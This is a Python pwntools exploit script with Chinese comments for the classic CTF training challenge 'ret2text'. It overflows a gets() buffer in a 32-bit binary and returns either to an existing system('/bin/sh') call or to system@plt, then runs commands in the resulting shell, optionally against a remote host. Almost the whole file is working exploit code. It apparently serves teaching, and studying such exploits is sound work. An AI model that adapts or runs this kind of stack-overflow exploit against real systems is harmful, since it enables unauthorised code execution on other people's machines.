#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2text —— 最基础的栈溢出 ROP：直接返回到程序 .text 段中现成的 system("/bin/sh")。

赛题条件（32 位 / Partial RELRO / 无 Canary / NX 开启 / 无 PIE）：
    main() 中使用 gets(buf) 造成无长度限制的栈溢出；
    secure() 中本来就有 system("/bin/sh") 的代码片段：
        0x0804863a: mov dword ptr [esp], 0x8048763  ; "/bin/sh"
        0x08048641: call 0x8048490 <system@plt>

利用思路（与课堂课件一致）：
    默认模式（MODE=text）：直接把返回地址覆盖为 0x0804863a，无需手工伪造参数栈帧；
    对比模式（MODE=plt）：返回到 system@plt + fake_ret + "/bin/sh"（等价于 ret2libc1 写法）。

运行前提：
    python3 + pwntools；需要 32 位运行库（Ubuntu: libc6-i386）。
用法：
    python3 exp_ret2text.py                 # 默认 .text 直跳并自动验证
    python3 exp_ret2text.py MODE=plt        # 对比：走 system@plt 传参
    python3 exp_ret2text.py CMD="ls -al"    # 自定义拿 shell 后执行的命令
    python3 exp_ret2text.py INTERACTIVE=1   # 交互式 shell
"""
from pathlib import Path
import os
import sys
import time

from pwn import *

HERE = Path(__file__).resolve().parent
BIN = HERE / "ret2text"

context.clear(arch="i386")
context.log_level = os.environ.get("LOG", "info")

OFFSET = 112            # ebp - buf(0x6c) + saved ebp(4)
SECURE_CALL = 0x0804863A  # secure() 中 mov [esp], "/bin/sh"; call system@plt


def start():
    if args.REMOTE:
        return remote(args.HOST or "127.0.0.1", int(args.PORT or 9999))
    return process(str(BIN), cwd=str(HERE))


def get_shell(io):
    """拿到 shell 后用一条命令回显证据；非交互环境下自动退出。"""
    time.sleep(1.0)  # 等 gets 读走 payload、system 真正起 shell，避免命令被 stdio 缓冲区吞掉
    if args.INTERACTIVE:
        io.interactive()
        return
    cmd = args.CMD or "id; whoami; pwd"
    io.sendline(cmd.encode() + b"; echo __PWNED__; exit")
    # 看到标记就立即停止接收，避免目标继续阻塞（有些题拿 shell 后主程序还在 read）
    out = b""
    while True:
        try:
            chunk = io.recv(timeout=3)
        except EOFError:
            break
        if not chunk:
            break
        out += chunk
        if b"__PWNED__" in out:
            break
    sys.stdout.write(out.decode(errors="replace"))
    if b"__PWNED__" not in out:
        log.failure("未拿到 shell（未观察到 __PWNED__ 标记）")
        sys.exit(1)
    log.success("成功拿到 shell，命令回显如上")


def main():
    elf = ELF(str(BIN), checksec=False)
    mode = (args.MODE or "text").lower()

    io = start()
    io.recvuntil(b"do you know anything?")
    if mode == "plt":
        system_plt = elf.plt["system"]
        bin_sh = next(elf.search(b"/bin/sh"))
        log.info(f"[MODE=plt] system@plt = {hex(system_plt)}   '/bin/sh' = {hex(bin_sh)}   offset = {OFFSET}")
        payload = flat(b"A" * OFFSET, system_plt, 0xDEADBEEF, bin_sh)
    else:
        log.info(f"[MODE=text] target = {hex(SECURE_CALL)} (secure() system('/bin/sh'))   offset = {OFFSET}")
        payload = flat(
            b"A" * OFFSET,      # 覆盖 buf[100] + 对齐填充 + saved ebp
            SECURE_CALL,        # 直接返回到 secure() 内的 system("/bin/sh") 调用点
        )
    assert b"\n" not in payload
    io.sendline(payload)
    get_shell(io)


if __name__ == "__main__":
    main()
